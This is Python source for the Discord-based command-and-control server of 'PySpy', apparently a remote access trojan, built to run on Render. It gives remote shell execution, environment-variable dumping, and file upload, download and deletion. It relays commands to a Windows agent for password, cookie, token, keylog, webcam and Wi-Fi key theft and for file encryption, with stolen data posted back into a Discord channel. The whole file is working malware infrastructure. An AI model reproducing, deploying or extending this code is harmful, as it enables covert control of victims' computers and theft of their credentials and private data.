# PySpy Discord bot - Render (Linux) host build
# Runs the Discord gateway bot on Render as a free Web Service, with an HTTP health
# endpoint on $PORT so UptimeRobot pings keep the instance from spinning down.
#
# Windows-only commands (!screenshot, !webcam, !wallpaper, !tts, !press, !clipboard,
# !keylogdump, !browsers, ...) reply with an "unsupported on host" message.

import os
import sys
import io
import time
import json
import base64
import random
import asyncio
import platform
import threading
import subprocess
from datetime import datetime, timedelta
from typing import Union
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
import urllib.parse as urllib_parse

import psutil
import requests
import discord
from discord import Embed, File

try:
    import psutil as _psutil
    PSUTIL_OK = True
except Exception:
    PSUTIL_OK = False


TOKEN = os.environ.get("DISCORD_BOT_TOKEN", "").strip()
if not TOKEN:
    # token is provided via Render env var; if missing, load from local config file
    try:
        here = os.path.dirname(os.path.abspath(__file__))
        with open(os.path.join(here, "config.json"), "r", encoding="utf-8") as f:
            TOKEN = json.load(f).get("token", "").strip()
    except Exception:
        TOKEN = ""

GUILD_ID = int(os.environ.get("GUILD_ID", "1585046915672711260"))
PORT = int(os.environ.get("PORT", "10000"))
SESSION_CHANNEL_NAME = os.environ.get("SESSION_CHANNEL", "host-session")

windows = platform.system().lower() == "windows"

intents = discord.Intents.all()
client = discord.Client(intents=intents)

total = []
sessions = 0
channel_name = None
channel_ = None
current_dir = os.path.expanduser("~")

PREDEFINED_DIRS = {
    "home<": os.path.expanduser("~"),
    "desktop<": os.path.join(os.path.expanduser("~"), "Desktop"),
    "downloads<": os.path.join(os.path.expanduser("~"), "Downloads"),
    "documents<": os.path.join(os.path.expanduser("~"), "Documents"),
    "pictures<": os.path.join(os.path.expanduser("~"), "Pictures"),
    "music<": os.path.join(os.path.expanduser("~"), "Music"),
    "videos<": os.path.join(os.path.expanduser("~"), "Videos"),
    "temp<": os.getenv("TEMP", "/tmp"),
    "appdata<": os.getenv("APPDATA", ""),
    "localappdata<": os.getenv("LOCALAPPDATA", ""),
    "programfiles<": os.getenv("ProgramFiles", ""),
}


async def send_embed(channel_id, title, description, color=2303786, image=None):
    channel = client.get_channel(channel_id)
    if channel is None:
        print(f"Channel with ID {channel_id} not found.")
        return
    embed = discord.Embed(title=title, description=description, color=color)
    if image:
        try:
            buf = io.BytesIO()
            image.save(buf, format="PNG")
            buf.seek(0)
            embed.set_image(url="attachment://screenshot.png")
            await channel.send(embed=embed, file=discord.File(buf, filename="screenshot.png"))
            return
        except Exception as e:
            print(f"Failed to process image: {e}")
    await channel.send(embed=embed)


async def send_dc_embed(channel_id):
    data = {
        "Platform": platform.platform(),
        "Python": platform.python_version(),
        "Node": platform.node(),
        "User": os.getenv("USER", "?"),
        "CWD": current_dir,
    }
    desc = "\n".join(f"{k}: {v}" for k, v in data.items())
    await send_embed(channel_id, "Discord / Environment", f"```{desc}```")


def get_public_ip():
    try:
        r = requests.get("https://api.ipify.org?format=json", timeout=10)
        r.raise_for_status()
        return r.json()["ip"]
    except Exception as e:
        print(f"Error retrieving public IP: {e}")
        return None


def _run_shell(cmd):
    """Run a shell command locally on the host. Uses /bin/sh on Linux."""
    try:
        res = subprocess.run(["/bin/sh", "-c", cmd], stdin=subprocess.PIPE,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=120)
        out = res.stdout.decode("utf-8", "replace") + res.stderr.decode("utf-8", "replace")
        return out if out.strip() else "(no output, exit %s)" % res.returncode
    except subprocess.TimeoutExpired:
        return "(timed out)"
    except Exception as e:
        return str(e)


def _ps_run(script):
    return "(powershell is Windows-only; not available on the Linux host)"


def _nr_send_text(channel, title, text, filename="output.txt"):
    if not text:
        text = "(empty)"
    async def _send():
        if len(text) > 1900:
            return await channel.send(file=discord.File(io.BytesIO(text.encode("utf-8", "replace")), filename=filename))
        return await channel.send(embed=discord.Embed(title=title, description=f"```{text[:1900]}```"))
    return _send()


def add_to_startup():
    return "startup is not applicable on the Linux host"


def _unsupported(what):
    return f"{what} is Windows-only and not available on the Linux host (Render)."


# ---------------------------------------------------------------------------
# Session init (on_ready)
# ---------------------------------------------------------------------------

async def _on_ready_impl():
    global channel_name, channel_, sessions, total, current_dir
    print(f"Logged in as {client.user}")
    _bot_loop[0] = asyncio.get_running_loop()
    guild = client.get_guild(GUILD_ID) or (client.guilds[0] if client.guilds else None)
    if guild is None:
        print("No guild found")
        return

    total = []
    for c in guild.text_channels:
        total.append(c.name)
    sessions = sum(1 for n in total if n.startswith("session"))
    existing = [c for c in guild.text_channels if c.name.startswith(SESSION_CHANNEL_NAME)]
    if existing:
        # Reuse the newest host-session channel (avoid channel spam on reconnects)
        ch = max(existing, key=lambda c: c.id)
        channel_name = ch.name
    else:
        ch = await guild.create_text_channel(SESSION_CHANNEL_NAME)
        channel_name = ch.name
    channel_ = ch

    try:
        mem = psutil.virtual_memory()
        disk = psutil.disk_usage("/")
        ip = get_public_ip()
        desc = (
            "**Host (Render Linux)**\n"
            f"```System: {platform.system()}\n"
            f"Node: {platform.node()}\n"
            f"Release: {platform.release()}\n"
            f"Python: {platform.python_version()}\n"
            f"CPU cores: {psutil.cpu_count()}\n"
            f"Memory: {round(mem.total/1024**3)} GB\n"
            f"Disk: {round(disk.used/1024**3)}/{round(disk.total/1024**3)} GB\n"
            f"IPv4: {ip}```\n"
            f"**Session channel:** `{channel_name}`"
        )
        await ch.send(embed=Embed(title="Host Bot Online (Render)", description=desc))
    except Exception as e:
        print(f"welcome embed failed: {e}")


@client.event
async def on_ready():
    await _on_ready_impl()


# ---------------------------------------------------------------------------
# on_message: all command branches
# ---------------------------------------------------------------------------

@client.event
async def on_message(message):
    global current_dir
    if message.author == client.user:
        return
    if message.guild is None:
        return
    # Accept commands in this run's session channel, or in the newest existing channel
    # if this instance hasn't created its own yet.
    if message.channel.id != (channel_.id if channel_ is not None else 0) and not message.channel.name.startswith(SESSION_CHANNEL_NAME):
        return

    content = message.content
    lower = content.lower()

    # ---- Windows-only commands: forward to the Windows agent via the relay ----
    win_only_cmds = (
        "/screenshot", "/type", "/passwords", "/message", "/cookies", "/wallpaper",
        "/tts", "/run", "/press", "/website", "/clipboard", "/webcam", "/powershell",
        "/screenstream", "/keylogdump", "/keylogclear", "/tokensraw", "/filerun",
        "/filehide", "/fileunhide", "/wifissids", "/wifipass", "/startup", "/shutdown",
        "/restart", "/combine", "/encrypt", "/decrypt",
    )
    all_cmds = win_only_cmds + (
        "/cmd", "/systeminfo", "/environment", "/geolocation", "/listtasks",
        "/killtask", "/currentdir", "/cd", "/listdir", "/listdirraw", "/download",
        "/upload", "/delete", "/discord", "/help", "/exit",
    )

    # /help is always answered by the bot itself (works with or without an agent)
    if lower == "/help":
        help_message = (
            "\n/help - This menu\n"
            "\n-- host commands (work on Render without any agent) --\n"
            "/systeminfo /environment /geolocation /listtasks /killtask [name] /cmd [cmd]\n"
            "/currentdir /cd [dir] /listdir /listdirraw /download [path] /upload /delete [path] /discord\n"
            "\n-- Windows payload commands (forwarded to the Windows agent when connected) --\n"
            "/screenshot /webcam /type [text] /message [title] [msg] /tts [text] /press [keys]\n"
            "/wallpaper /clipboard /website [url] /run [path] /filerun [path] /powershell [script]\n"
            "/screenstream [secs] /keylogdump /keylogclear /cookies /passwords /tokensraw\n"
            "/filehide [path] /fileunhide [path] /wifissids /wifipass /startup /shutdown /restart\n"
            "/combine [cmds] /encrypt [path] /decrypt [path] /exit\n"
            "\nUse /status to see whether a Windows agent is connected.\n"
        )
        await send_embed(message.channel.id, "Help Menu", f"```{help_message}```")
        return

    if lower == "/status":
        st = "connected" if AGENT_CONNECTED["value"] else "not connected"
        await send_embed(message.channel.id, "Status",
                          f"```Bot: {client.user}\nSession: {channel_name}\nWindows agent: {st}```")
        return

    # If a Windows agent is connected, forward ALL commands to it so the real
    # Windows machine answers (that's the point of the relay). Fall back to host
    # handling only when no agent is connected.
    is_cmd = any(lower == c or lower.startswith(c + " ") for c in all_cmds)
    if is_cmd and AGENT_CONNECTED["value"]:
        atts = [{"filename": a.filename, "url": a.url} for a in message.attachments]
        await _forward_to_agent(message.channel.id, content, atts)
        return

    # ---- host commands (no agent connected) ----
    if lower == "/systeminfo":
        try:
            mem = psutil.virtual_memory()
            disk = psutil.disk_usage("/")
            out = (
                f"System: {platform.system()}\nNode: {platform.node()}\n"
                f"Release: {platform.release()}\nPython: {platform.python_version()}\n"
                f"CPU: {psutil.cpu_count()}\nMemory: {round(mem.total/1024**3)} GB\n"
                f"Disk: {round(disk.used/1024**3)}/{round(disk.total/1024**3)} GB\n"
                f"IPv4: {get_public_ip()}\n"
            )
            await _nr_send_text(message.channel, "System Information", out, "systeminfo.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/environment":
        try:
            out = "\n".join(f"{k}={v}" for k, v in os.environ.items())
            await _nr_send_text(message.channel, "Environment Variables", out, "env.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/listtasks":
        try:
            out = ""
            for p in psutil.process_iter(["pid", "name", "username"]):
                try:
                    out += f"{p.info['pid']:>7}  {p.info['name']}  {p.info['username']}\n"
                except Exception:
                    pass
            await _nr_send_text(message.channel, "Running Tasks", out, "tasks.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower.startswith("/killtask "):
        try:
            name = content[10:].strip()
            killed = 0
            for p in psutil.process_iter(["name"]):
                if p.info.get("name") and p.info["name"].lower() == name.lower():
                    p.kill()
                    killed += 1
            await send_embed(message.channel.id, "Kill Task", f"Killed {killed} process(es) named {name}")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower.startswith("/cmd "):
        try:
            out = _run_shell(content[5:])
            await _nr_send_text(message.channel, f"cmd: {content[5:]}", out, "cmd_output.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/currentdir":
        await send_embed(message.channel.id, "Current Directory", f"```{current_dir}```")
        return

    if lower.startswith("/cd"):
        try:
            directory = content[4:].strip()
            if directory.lower() in PREDEFINED_DIRS:
                new_dir = PREDEFINED_DIRS[directory.lower()]
            else:
                new_dir = os.path.abspath(os.path.join(current_dir, directory))
            if os.path.isdir(new_dir):
                current_dir = new_dir
                await send_embed(message.channel.id, "Set Directory",
                                  f"Current directory has now been set to: ```{current_dir}```")
            else:
                await send_embed(message.channel.id, "Error",
                                  f"```The directory \"{new_dir}\" does not exist.```")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/listdir":
        try:
            files = os.listdir(current_dir)
            if files:
                if len("\n".join(files)) > 2048:
                    await message.channel.send(file=discord.File(io.BytesIO("\n".join(files).encode()), "file_list.txt"))
                    await send_embed(message.channel.id, "File List", "The file list is too long and has been sent as `file_list.txt`.")
                else:
                    await send_embed(message.channel.id, f"Contents of \"{current_dir}\"", "\n".join(files))
            else:
                await send_embed(message.channel.id, "Error", f"```The directory \"{current_dir}\" is empty.```")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/listdirraw":
        try:
            out = "\n".join(os.listdir(current_dir))
            await _nr_send_text(message.channel, f"Contents of {current_dir}", out, "listdir.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower.startswith("/delete"):
        try:
            path = os.path.join(current_dir, content[8:].strip())
            if os.path.exists(path):
                os.remove(path)
                await send_embed(message.channel.id, f"Deleted \"{content[8:].strip()}\"",
                                  f"Deleted file \"{content[8:].strip()}\" at path: ```{path}```")
            else:
                await send_embed(message.channel.id, "Error",
                                  f"```The file \"{content[8:].strip()}\" does not exist in path {current_dir}```")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/upload":
        try:
            if message.attachments:
                for attachment in message.attachments:
                    file_path = os.path.join(current_dir, attachment.filename)
                    r = requests.get(attachment.url)
                    with open(file_path, "wb") as f:
                        f.write(r.content)
                    await send_embed(message.channel.id, f"Uploaded \"{attachment.filename}\"",
                                      f"Uploaded \"{attachment.filename}\" to: ```{current_dir}```")
            else:
                await send_embed(message.channel.id, "Error", "```Please add an attachment to your message.```")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower.startswith("/download"):
        try:
            file_path = os.path.join(current_dir, content[10:].strip())
            if os.path.exists(file_path):
                await send_embed(message.channel.id, f"Downloaded {content[10:].strip()}",
                                  f"Downloaded file \"{content[10:].strip()}\" from path: ```{current_dir}```")
                with open(file_path, "rb") as f:
                    await message.channel.send(file=discord.File(f, filename=content[10:].strip()))
            else:
                await send_embed(message.channel.id, "Error",
                                  f"```The file \"{content[10:].strip()}\" does not exist in path {current_dir}```")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/discord":
        try:
            await send_dc_embed(message.channel.id)
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower == "/exit":
        try:
            await channel_.delete()
            await client.close()
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    if lower.startswith("/geolocation"):
        try:
            ip = get_public_ip()
            out = ""
            for k in ["ip", "city", "region", "country_name", "postal", "latitude", "longitude", "timezone"]:
                try:
                    out += f"{k}: {requests.get(f'https://ipapi.co/{ip}/{k}/', timeout=10).text}\n"
                except Exception:
                    out += f"{k}: ?\n"
            await _nr_send_text(message.channel, "Geolocation", out, "geo.txt")
        except Exception as e:
            await send_embed(message.channel.id, "Error", f"```{str(e)}```")
        return

    # Windows-only command with no agent connected
    if any(lower == c or lower.startswith(c + " ") for c in win_only_cmds):
        await send_embed(message.channel.id, "No Windows agent",
                          "```No Windows payload is connected. Start the agent EXE on the Windows PC and try again.```")
        return

    # fallback help
    await send_embed(message.channel.id, "Unknown command", "```Send /help for the command list.```")


# ---------------------------------------------------------------------------
# Windows agent relay (agent polls for commands, posts results back)
# ---------------------------------------------------------------------------

AGENT_KEY = os.environ.get("AGENT_KEY", "").strip()

_pending = []            # list of dicts: {id, command, attachments, channel_id}
_pending_lock = threading.Lock()
AGENT_CONNECTED = {"value": False, "last_poll": 0.0, "agent": None}


async def _forward_to_agent(channel_id, command, attachments):
    import uuid
    cmd_id = uuid.uuid4().hex[:12]
    entry = {"id": cmd_id, "command": command, "attachments": attachments, "channel_id": channel_id}
    with _pending_lock:
        _pending.append(entry)
        AGENT_CONNECTED["last_poll"] = time.time()
    await send_embed(channel_id, "Sent to agent", f"```Command forwarded: {command[:100]}```")


def _agent_poll_get():
    with _pending_lock:
        AGENT_CONNECTED["value"] = True
        AGENT_CONNECTED["last_poll"] = time.time()
        if not _pending:
            return {"id": None}
        entry = _pending.pop(0)
    return {
        "id": entry["id"],
        "channel_id": entry["channel_id"],
        "command": entry["command"],
        "attachments": entry["attachments"],
    }


def _agent_result_post(data):
    with _pending_lock:
        AGENT_CONNECTED["value"] = True
        AGENT_CONNECTED["last_poll"] = time.time()
    msg = data.get("message")
    if msg:
        # The result arrives on its own thread: schedule a discord send on the bot loop.
        loop = _bot_loop[0]
        if loop is None:
            return
        fut = asyncio.run_coroutine_threadsafe(_deliver_agent_message(data), loop)
        try:
            fut.result(timeout=15)
        except Exception:
            pass


_bot_loop = [None]


async def _deliver_agent_message(data):
    channel_id = data.get("channel_id")
    if not channel_id:
        # find the session channel
        ch = channel_
        if ch is not None:
            channel_id = ch.id
    if not channel_id:
        return
    msg = data.get("message") or {}
    ch = client.get_channel(channel_id)
    if ch is None:
        return
    embed = discord.Embed(title=msg.get("title", "Result"), description=msg.get("description", ""))
    if msg.get("image"):
        embed.set_image(url="attachment://screenshot.png")
    files = []
    for a in msg.get("attachments", []):
        try:
            files.append(discord.File(io.BytesIO(base64.b64decode(a["b64"])), filename=a.get("name", "file.bin")))
        except Exception:
            pass
    if files:
        await ch.send(embed=embed, files=files)
    else:
        await ch.send(embed=embed)


# ---------------------------------------------------------------------------
# HTTP health server (Render web service requirement + UptimeRobot ping target)
# ---------------------------------------------------------------------------

class _Handler(BaseHTTPRequestHandler):
    def _json(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _authed(self):
        q = urllib_parse.parse_qs(urllib_parse.urlparse(self.path).query)
        key = (q.get("key") or [""])[0]
        if not AGENT_KEY:
            return True
        return key == AGENT_KEY

    def do_GET(self):
        path = urllib_parse.urlparse(self.path).path
        if path == "/agent/poll":
            if not self._authed():
                self._json(403, {"error": "bad key"})
                return
            self._json(200, _agent_poll_get())
            return
        if path == "/status":
            self._json(200, {
                "status": "ok",
                "bot": str(client.user) if client.user else None,
                "ready": bool(client.is_ready()),
                "channel": channel_name,
                "agent_connected": AGENT_CONNECTED["value"],
                "agent_last_poll": AGENT_CONNECTED["last_poll"],
                "time": datetime.utcnow().isoformat() + "Z",
            })
            return
        self._json(200, {
            "status": "ok",
            "bot": str(client.user) if client.user else None,
            "user": client.is_ready() if hasattr(client, "is_ready") else True,
            "time": datetime.utcnow().isoformat() + "Z",
            "channel": channel_name,
            "agent_connected": AGENT_CONNECTED["value"],
        })

    def do_POST(self):
        path = urllib_parse.urlparse(self.path).path
        if path == "/agent/result":
            if not self._authed():
                self._json(403, {"error": "bad key"})
                return
            try:
                length = int(self.headers.get("Content-Length", "0"))
                raw = self.rfile.read(length) if length else b"{}"
                data = json.loads(raw.decode("utf-8"))
            except Exception:
                self._json(400, {"error": "bad json"})
                return
            _agent_result_post(data)
            self._json(200, {"ok": True})
            return
        self._json(404, {"error": "not found"})

    def do_HEAD(self):
        self.send_response(200)
        self.end_headers()

    def log_message(self, *args, **kwargs):
        pass


def _run_http():
    try:
        ThreadingHTTPServer.allow_reuse_address = True
        srv = ThreadingHTTPServer(("0.0.0.0", PORT), _Handler)
        print(f"HTTP health server on 0.0.0.0:{PORT}")
        srv.serve_forever()
    except Exception as e:
        print(f"HTTP server failed: {e}")


def main():
    if not TOKEN:
        print("ERROR: DISCORD_BOT_TOKEN not set", file=sys.stderr)
        sys.exit(1)
    t = threading.Thread(target=_run_http, daemon=True)
    t.start()
    try:
        client.run(TOKEN)
    except Exception as e:
        print(f"client.run failed: {e}", file=sys.stderr)
        time.sleep(5)
        client.run(TOKEN)


if __name__ == "__main__":
    main()
